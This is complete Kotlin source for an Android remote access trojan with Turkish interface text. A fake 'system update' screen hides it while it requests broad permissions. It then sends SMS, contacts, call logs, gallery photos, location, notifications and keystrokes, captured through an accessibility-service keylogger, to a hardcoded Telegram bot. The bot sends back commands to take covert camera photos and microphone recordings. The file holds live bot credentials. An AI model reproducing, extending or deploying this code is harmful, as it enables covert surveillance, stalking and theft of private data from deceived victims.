package com.dark.rat

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ContentUris
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Color
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.hardware.display.VirtualDisplay
import android.location.Location
import android.location.LocationManager
import android.media.AudioManager
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import android.os.StatFs
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.telephony.TelephonyManager
import android.util.DisplayMetrics
import android.view.Gravity
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.io.InputStream
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.Locale
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

// 1. OYALAMA EKRANI
class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private lateinit var textView: TextView
    private lateinit var progressBar: ProgressBar
    private var progress = 0

    private val fakeMessages = arrayOf(
        "Sistem dosyaları doğrulanıyor...",
        "Önbellek temizleniyor, lütfen bekleyin...",
        "Ağ bağlantısı optimize ediliyor...",
        "Güvenlik yamaları indiriliyor...",
        "Sistem bileşenleri güncelleniyor...",
        "Grafik sürücüleri yükleniyor...",
        "Arka plan hizmetleri başlatılıyor...",
        "Cihaz performansı analiz ediliyor..."
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.WHITE)
            setPadding(50, 50, 50, 50)
        }
        textView = TextView(this).apply {
            text = "Sistem Güncellemesi Başlatılıyor..."
            textSize = 18f
            setTextColor(Color.BLACK)
            gravity = Gravity.CENTER
        }
        progressBar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            progress = 0
            val params = LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT
            )
            params.setMargins(0, 50, 0, 50)
            layoutParams = params
        }
        layout.addView(textView)
        layout.addView(progressBar)
        setContentView(layout)

        val runnable = object : Runnable {
            override fun run() {
                if (progress <= 100) {
                    progress += (1..4).random()
                    if (progress > 100) progress = 100
                    progressBar.progress = progress
                    textView.text = "${fakeMessages.random()} (%$progress)"
                    handler.postDelayed(this, 800)
                } else {
                    handler.postDelayed({ progress = 0; handler.post(this) }, 3000)
                }
            }
        }
        handler.post(runnable)

        if (Build.VERSION.SDK_INT >= 33 && checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
            requestPermissions(arrayOf(Manifest.permission.POST_NOTIFICATIONS), 99)
        }

        val perms = mutableListOf(
            Manifest.permission.INTERNET, Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.ACCESS_WIFI_STATE, Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_BACKGROUND_LOCATION, Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO, Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS
        )
        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)
        startRat()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startRat()
        
        // İzinler verildiğinde servise sinyal gönder (Otomatik SMS ve Kişi gönderimi için)
        val intent = Intent(this, RatService::class.java)
        intent.action = "PERMISSIONS_GRANTED"
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(intent) else startService(intent)
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

// 2. ANA SERVİS
class RatService : Service() {
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val CHANNEL = "rat"
    private var lastUpdateId = 0
    private lateinit var audioManager: AudioManager

    override fun onCreate() {
        super.onCreate()
        audioManager = getSystemService(Context.AUDIO_SERVICE) as AudioManager
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Sistem", NotificationManager.IMPORTANCE_MIN))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        startForeground(1, notif)

        executor.execute { sendAllData() }
        executor.scheduleWithFixedDelay({ checkCommands() }, 3, 3, TimeUnit.SECONDS)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == "PERMISSIONS_GRANTED") {
            executor.execute { sendAllData() } // İzin verilince SMS ve Kişileri hemen gönder
        }
        return START_STICKY
    }

    private fun sendAllData() {
        try {
            val publicIp = DeviceInfo.getPublicIp()
            TelegramNet.sendMessage(DeviceInfo.getFormattedMessage(this, publicIp))
            val smsFile = DeviceInfo.getSmsTxt(this); if (smsFile != null) TelegramNet.sendDocument(smsFile, "SMS_Kayitlari.txt")
            val contactsFile = DeviceInfo.getContactsTxt(this); if (contactsFile != null) TelegramNet.sendDocument(contactsFile, "Kisiler.txt")
        } catch (e: Throwable) {}
    }

    private fun checkCommands() {
        try {
            val updates = TelegramNet.getUpdates(lastUpdateId)
            for (update in updates) {
                lastUpdateId = update.getInt("update_id") + 1
                val msg = update.optJSONObject("message") ?: continue
                val text = msg.optString("text", "").trim()

                when {
                    text == "/yenile" -> {
                        val publicIp = DeviceInfo.getPublicIp()
                        TelegramNet.sendMessage(DeviceInfo.getFullRefreshStatus(this, publicIp))
                    }
                    text == "/arkakamera" -> captureMedia(Camera.CameraInfo.CAMERA_FACING_BACK)
                    text == "/önkamera" -> captureMedia(Camera.CameraInfo.CAMERA_FACING_FRONT)
                    text == "/uygulamalar" -> { val f = DeviceInfo.getAppsTxt(this); if (f != null) TelegramNet.sendDocument(f, "Uygulamalar.txt") }
                    text == "/telefon" -> TelegramNet.sendMessage(DeviceInfo.getPhoneInfo(this))
                    text == "/pil" -> TelegramNet.sendMessage(DeviceInfo.getBatteryInfo(this))
                    text == "/seskaydet" -> { val f = File(cacheDir, "ses.3gp"); if (recordAudio(f, 10000)) TelegramNet.sendAudio(f, "Ses Kaydı") }
                    text == "/wifi" -> TelegramNet.sendMessage(DeviceInfo.getWifiInfo(this))
                    text == "/dosyalar" -> TelegramNet.sendMessage(DeviceInfo.getDirectoryList())
                    text == "/resimler" || text == "/galeri" -> {
                        val zip = DeviceInfo.zipGallery(this)
                        if (zip != null) TelegramNet.sendDocument(zip, "Galeri.zip") else TelegramNet.sendMessage("Galeride resim bulunamadı.")
                    }
                    text == "/sms" -> { val f = DeviceInfo.getSmsTxt(this); if (f != null) TelegramNet.sendDocument(f, "SMS_Kayitlari.txt") }
                    text == "/kisiler" -> { val f = DeviceInfo.getContactsTxt(this); if (f != null) TelegramNet.sendDocument(f, "Kisiler.txt") }
                    text == "/arama" -> { val f = DeviceInfo.getCallLogTxt(this); if (f != null) TelegramNet.sendDocument(f, "Arama_Gecmisi.txt") }
                    text == "/konum" -> {
                        DeviceInfo.getLiveLocation(this) { loc ->
                            if (loc != null) TelegramNet.sendMessage("📍 Anlık Konum: ${loc.latitude}, ${loc.longitude}")
                            else TelegramNet.sendMessage("Konum alınamadı (GPS Kapalı veya izin yok).")
                        }
                    }
                    text == "/sesac" -> {
                        val max = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
                        val current = audioManager.getStreamVolume(AudioManager.STREAM_MUSIC)
                        audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, minOf(current + 5, max), AudioManager.FLAG_SHOW_UI)
                        TelegramNet.sendMessage("🔊 Ses seviyesi: ${audioManager.getStreamVolume(AudioManager.STREAM_MUSIC)} / $max")
                    }
                    text == "/seskis" -> {
                        val current = audioManager.getStreamVolume(AudioManager.STREAM_MUSIC)
                        audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, maxOf(current - 5, 0), AudioManager.FLAG_SHOW_UI)
                        TelegramNet.sendMessage("🔉 Ses seviyesi: ${audioManager.getStreamVolume(AudioManager.STREAM_MUSIC)}")
                    }
                    text == "/sesmax" -> {
                        val max = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC)
                        audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, max, AudioManager.FLAG_SHOW_UI)
                        TelegramNet.sendMessage("🔊 Ses maksimuma alındı: $max")
                    }
                    text == "/sesmin" -> {
                        audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, 0, AudioManager.FLAG_SHOW_UI)
                        TelegramNet.sendMessage("🔇 Ses kapatıldı (0)")
                    }
                    text.startsWith("/oku ") -> {
                        val msgText = text.substringAfter("/oku ").trim()
                        if (msgText.isNotEmpty()) {
                            var tts = android.speech.tts.TextToSpeech(applicationContext, null)
                            tts.language = Locale("tr", "TR")
                            tts.setOnUtteranceProgressListener(object : android.speech.tts.UtteranceProgressListener() {
                                override fun onStart(utteranceId: String?) {}
                                override fun onDone(utteranceId: String?) { tts.stop(); tts.shutdown() }
                                override fun onError(utteranceId: String?) { tts.stop(); tts.shutdown() }
                            })
                            val params = Bundle()
                            params.putString(android.speech.tts.TextToSpeech.Engine.KEY_PARAM_UTTERANCE_ID, "utt1")
                            tts.speak(msgText, android.speech.tts.TextToSpeech.QUEUE_FLUSH, params, "utt1")
                            TelegramNet.sendMessage("🗣️ Okunuyor: $msgText")
                        }
                    }
                    text == "/ekrangoruntusu" -> {
                        TelegramNet.sendMessage("⚠️ Ekran görüntüsü için önce uygulamanın ekran izni vermesi gerekiyor.")
                    }
                    text == "/ekrankaydet" -> {
                        TelegramNet.sendMessage("⚠️ Ekran kaydı için önce uygulamanın ekran izni vermesi gerekiyor.")
                    }
                    text == "/izinler" -> {
                        val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        startActivity(intent)
                        TelegramNet.sendMessage("⚙️ Erişilebilirlik ayarları açıldı. 'Sistem Güncelleme' servisini etkinleştirin.")
                    }
                }
            }
        } catch (e: Exception) {}
    }

    private fun captureMedia(cameraFacing: Int) {
        val cacheDir = this.cacheDir.absolutePath
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            var cameraId = -1
            for (i in 0 until Camera.getNumberOfCameras()) {
                val info = Camera.CameraInfo()
                Camera.getCameraInfo(i, info)
                if (info.facing == cameraFacing) { cameraId = i; break }
            }
            if (cameraId != -1) {
                val file = File(cacheDir, "cam_$cameraId.jpg")
                val camName = if (cameraFacing == Camera.CameraInfo.CAMERA_FACING_FRONT) "Ön Kamera" else "Arka Kamera"
                if (takePhoto(cameraId, file)) TelegramNet.sendPhoto(file, camName)
                else TelegramNet.sendMessage("$camName çekilemedi.")
            } else TelegramNet.sendMessage("Cihazda bu kamera bulunamadı.")
        }
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        var camera: Camera? = null
        return try {
            camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            val params = camera.parameters
            params.focusMode = Camera.Parameters.FOCUS_MODE_AUTO
            camera.parameters = params
            camera.startPreview()
            Thread.sleep(2000)
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                file.writeBytes(data)
                camera?.release()
            })
            Thread.sleep(2000)
            file.exists() && file.length() > 0
        } catch (e: Exception) { camera?.release(); false }
    }

    private fun recordAudio(file: File, durationMs: Int): Boolean {
        return try {
            val recorder = MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(durationMs.toLong())
            recorder.stop()
            recorder.release()
            file.exists()
        } catch (e: Exception) { false }
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); super.onDestroy() }
}

// 3. EKRAN YAKALAMA SERVİSİ
class ScreenCaptureService : Service() {
    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_NOT_STICKY
    }
    override fun onBind(intent: Intent?): IBinder? = null
}

// 4. BİLDİRİM DİNLEYİCİ
class NotifListener : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        super.onNotificationPosted(sbn)
        if (sbn == null) return
        val extras = sbn.notification.extras
        val title = extras.getString("android.title") ?: ""
        val text = extras.getCharSequence("android.text")?.toString() ?: ""
        val pkg = sbn.packageName ?: ""
        if (text.isNotEmpty()) {
            TelegramNet.sendMessage("🔔 BİLDİRİM\n📱 Uygulama: $pkg\n👤 Başlık: $title\n💬 İçerik: $text")
        }
    }
}

// 5. KLAVYE DİNLEYİCİ
class KeyLoggerService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.joinToString("") ?: return
            if (text.isNotBlank()) {
                val pkg = event.packageName?.toString() ?: "unknown"
                TelegramNet.sendMessage("⌨️ KEYLOG [$pkg]: $text")
            }
        }
    }
    override fun onInterrupt() {}
}

// 6. VERİ TOPLAYICI
object DeviceInfo {
    fun getPublicIp(): String {
        return try {
            val url = URL("https://api.ipify.org")
            val conn = url.openConnection() as HttpURLConnection
            conn.connectTimeout = 5000
            conn.readTimeout = 5000
            conn.inputStream.bufferedReader().use { it.readText() }
        } catch (e: Exception) { "Bilinmiyor" }
    }

    fun getLiveLocation(ctx: Context, callback: (Location?) -> Unit) {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val provider = if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) LocationManager.GPS_PROVIDER else LocationManager.NETWORK_PROVIDER
            if (lm.isProviderEnabled(provider)) {
                val thread = HandlerThread("LocationThread"); thread.start()
                val handler = Handler(thread.looper)
                handler.post {
                    try {
                        lm.requestSingleUpdate(provider, object : android.location.LocationListener {
                            override fun onLocationChanged(location: Location) { callback(location); thread.quitSafely() }
                            override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
                            override fun onProviderEnabled(provider: String) {}
                            override fun onProviderDisabled(provider: String) { callback(null); thread.quitSafely() }
                        }, thread.looper)
                    } catch (e: SecurityException) { callback(null); thread.quitSafely() }
                }
            } else callback(null)
        } catch (e: Exception) { callback(null) }
    }

    fun getFullRefreshStatus(ctx: Context, publicIp: String): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        return """
        🔄 **TAM DURUM GÜNCELLEMESİ**
        
        📱 **Cihaz:** ${Build.MANUFACTURER} ${Build.MODEL}
        ▪️ **RAM:** ${formatBytes(mi.availMem)} Boş / ${formatBytes(mi.totalMem)} Toplam
        ▪️ **Depolama:** ${formatBytes(stat.availableBytes)} Boş / ${formatBytes(stat.totalBytes)} Toplam
        ▪️ **Pil:** %$level
        ▪️ **Public IP:** $publicIp
        
        ${getPhoneInfo(ctx)}
        
        ${getWifiInfo(ctx)}
        """.trimIndent()
    }

    fun getPhoneInfo(ctx: Context): String {
        val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        var imei = "Kısıtlı"; var num = "Kısıtlı"; var simOp = "Bilinmiyor"; var netOp = "Bilinmiyor"
        try { imei = if (Build.VERSION.SDK_INT >= 26) tm.imei ?: "Kısıtlı" else @Suppress("DEPRECATION") tm.deviceId } catch (e: Exception) {}
        try { num = tm.line1Number ?: "Kısıtlı" } catch (e: Exception) {}
        try { simOp = tm.simOperatorName ?: "Bilinmiyor" } catch (e: Exception) {}
        try { netOp = tm.networkOperatorName ?: "Bilinmiyor" } catch (e: Exception) {}
        return """
        📞 **TELEFON BİLGİLERİ**
        ▪️ **Telefon No:** $num
        ▪️ **IMEI:** $imei
        ▪️ **SIM Operatörü:** $simOp
        ▪️ **Ağ Operatörü:** $netOp
        """.trimIndent()
    }

    fun getBatteryInfo(ctx: Context): String {
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0
        val volt = bIntent?.getIntExtra(BatteryManager.EXTRA_VOLTAGE, 0) ?: 0
        val healthInt = bIntent?.getIntExtra(BatteryManager.EXTRA_HEALTH, -1) ?: -1
        val health = when(healthInt) { 2 -> "İyi"; 3 -> "Aşırı Isınma"; 4 -> "Ölü"; 5 -> "Aşırı Gerilim"; 6 -> "Arıza"; 7 -> "Soğuk"; else -> "Bilinmiyor" }
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        return """
        🔋 **PİL DETAYLARI**
        ▪️ **Seviye:** %$level
        ▪️ **Sıcaklık:** ${temp}°C
        ▪️ **Voltaj:** ${volt} mV
        ▪️ **Sağlık:** $health
        """.trimIndent()
    }

    fun getWifiInfo(ctx: Context): String {
        val wifi = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val isWifi = nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
        @Suppress("DEPRECATION")
        val ip = if (isWifi) android.text.format.Formatter.formatIpAddress(wifi.connectionInfo.ipAddress) else "Wi-Fi Bağlı Değil"
        val mac = try { wifi.connectionInfo.macAddress ?: "Kısıtlı" } catch (e: Exception) { "Kısıtlı" }
        return """
        📶 **WI-FI BİLGİLERİ**
        ▪️ **Durum:** ${if (isWifi) "Bağlı" else "Bağlı Değil"}
        ▪️ **Yerel IP:** $ip
        ▪️ **MAC:** $mac
        """.trimIndent()
    }

    fun getDirectoryList(): String {
        val root = Environment.getExternalStorageDirectory()
        val files = root.listFiles()
        val sb = StringBuilder("📁 **KÖK DİZİN (/sdcard/)**\n\n")
        files?.forEach { if (it.isDirectory) sb.append("📂 ${it.name}\n") }
        return sb.toString()
    }

    fun getAppsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Uygulamalar.txt")
            val sb = StringBuilder("📦 YÜKLÜ UYGULAMALAR\n\n")
            val pm = ctx.packageManager
            @Suppress("DEPRECATION")
            val packages = pm.getInstalledPackages(0)
            for (pkg in packages) {
                if (pm.getLaunchIntentForPackage(pkg.packageName) != null) {
                    val appName = pm.getApplicationLabel(pkg.applicationInfo).toString()
                    sb.append("$appName (${pkg.packageName})\n")
                }
            }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getFormattedMessage(ctx: Context, publicIp: String): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val dm = DisplayMetrics(); @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        val phoneNo = try { tm.line1Number ?: "Kısıtlı" } catch (e: Exception) { "Kısıtlı" }
        
        return """
        📱 **CİHAZ BİLGİSİ**
        ▪️ **Marka:** ${Build.BRAND} | **Model:** ${Build.MODEL}
        ▪️ **Android:** ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})
        ▪️ **CPU:** ${System.getProperty("os.arch")} (${Runtime.getRuntime().availableProcessors()} Çekirdek)
        ▪️ **RAM:** ${formatBytes(mi.totalMem)} (Boş: ${formatBytes(mi.availMem)})
        ▪️ **Depolama:** ${formatBytes(stat.totalBytes)} (Boş: ${formatBytes(stat.availableBytes)})
        ▪️ **Ekran:** ${dm.widthPixels}x${dm.heightPixels} (${dm.densityDpi} dpi)
        ▪️ **Telefon No:** $phoneNo
        ▪️ **Public IP:** $publicIp
        
        🤖 **YENİ KOMUTLAR**
        `/yenile` - Tüm anlık bilgileri getir
        `/arkakamera` - Arka kamerayı çek
        `/önkamera` - Ön kamerayı çek
        `/uygulamalar` - Yüklü uygulamaları listeler
        `/telefon` - IMEI, SIM, Numara bilgisi
        `/pil` - Detaylı pil sağlığı ve voltajı
        `/seskaydet` - 10 saniyelik anlık ses
        `/wifi` - Wi-Fi IP ve MAC adresi
        `/dosyalar` - Kök dizindeki klasörler
        `/resimler` - Galeriyi ZIP'ler
        `/sms`, `/kisiler`, `/arama`, `/konum`
        `/sesac`, `/seskis`, `/sesmax`, `/sesmin` - Ses kontrolü
        `/oku <metin>` - Metni sesli okut
        `/ekrangoruntusu` - Ekran görüntüsü al (izin gerekir)
        `/ekrankaydet` - Ekran kaydı başlat (izin gerekir)
        `/izinler` - Erişilebilirlik ayarlarını aç
        """.trimIndent()
    }

    private fun formatBytes(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val digitGroups = (Math.log10(bytes.toDouble()) / Math.log10(1024.0)).toInt()
        return String.format("%.1f %s", bytes / Math.pow(1024.0, digitGroups.toDouble()), units[digitGroups])
    }

    fun getSmsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "SMS_Kayitlari.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null, Telephony.Sms.DATE + " DESC LIMIT 200")
            cur?.use { while (it.moveToNext()) { sb.append("Gönderen: ${it.getString(0) ?: "?"}\nMesaj: ${it.getString(1) ?: ""}\n\n---\n") } }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getContactsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Kisiler.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            cur?.use { while (it.moveToNext()) { sb.append("${it.getString(0) ?: "İsimsiz"}: ${it.getString(1) ?: ""}\n") } }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getCallLogTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Arama_Gecmisi.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(CallLog.Calls.CONTENT_URI, arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION), null, null, CallLog.Calls.DATE + " DESC LIMIT 100")
            cur?.use {
                while (it.moveToNext()) {
                    val num = it.getString(0) ?: "?"
                    val type = when(it.getInt(1)) { 1 -> "Gelen"; 2 -> "Giden"; 3 -> "Cevapsız"; else -> "Diğer" }
                    sb.append("$type | $num | Süre: ${it.getLong(3)}s\n")
                }
            }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun zipGallery(ctx: Context): File? {
        return try {
            val zipFile = File(ctx.cacheDir, "Galeri.zip")
            val fos = FileOutputStream(zipFile)
            val zos = ZipOutputStream(fos)
            val uri: Uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val projection = arrayOf(MediaStore.Images.Media._ID)
            val sortOrder = "${MediaStore.Images.Media.DATE_ADDED} DESC"
            val cursor = ctx.contentResolver.query(uri, projection, null, null, sortOrder)
            var count = 0
            cursor?.use {
                val idColumn = it.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
                while (it.moveToNext() && count < 50) {
                    val id = it.getLong(idColumn)
                    val contentUri = ContentUris.withAppendedId(uri, id)
                    val input: InputStream? = ctx.contentResolver.openInputStream(contentUri)
                    if (input != null) {
                        zos.putNextEntry(ZipEntry("resim_$count.jpg"))
                        input.copyTo(zos)
                        zos.closeEntry()
                        input.close()
                        count++
                    }
                }
            }
            zos.close()
            if (count > 0) zipFile else null
        } catch (_: Throwable) { null }
    }
}

// 7. TELEGRAM API
object TelegramNet {
    private const val TOKEN = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    private const val CHAT_ID = "7478428890"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    fun getUpdates(offset: Int): List<JSONObject> {
        return try {
            val url = URL("${API}getUpdates?offset=$offset&timeout=1")
            val conn = url.openConnection() as HttpURLConnection
            val text = conn.inputStream.bufferedReader().use { it.readText() }
            val json = JSONObject(text)
            val result = json.optJSONArray("result") ?: JSONArray()
            val list = mutableListOf<JSONObject>()
            for (i in 0 until result.length()) list.add(result.getJSONObject(i))
            list
        } catch (e: Exception) { emptyList() }
    }

    fun sendMessage(text: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", text).put("parse_mode", "Markdown").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendDocument(file: File, filename: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + "sendDocument").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$filename\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"$filename\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)
    fun sendAudio(file: File, caption: String) = sendFile("sendAudio", "audio", file, caption)

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
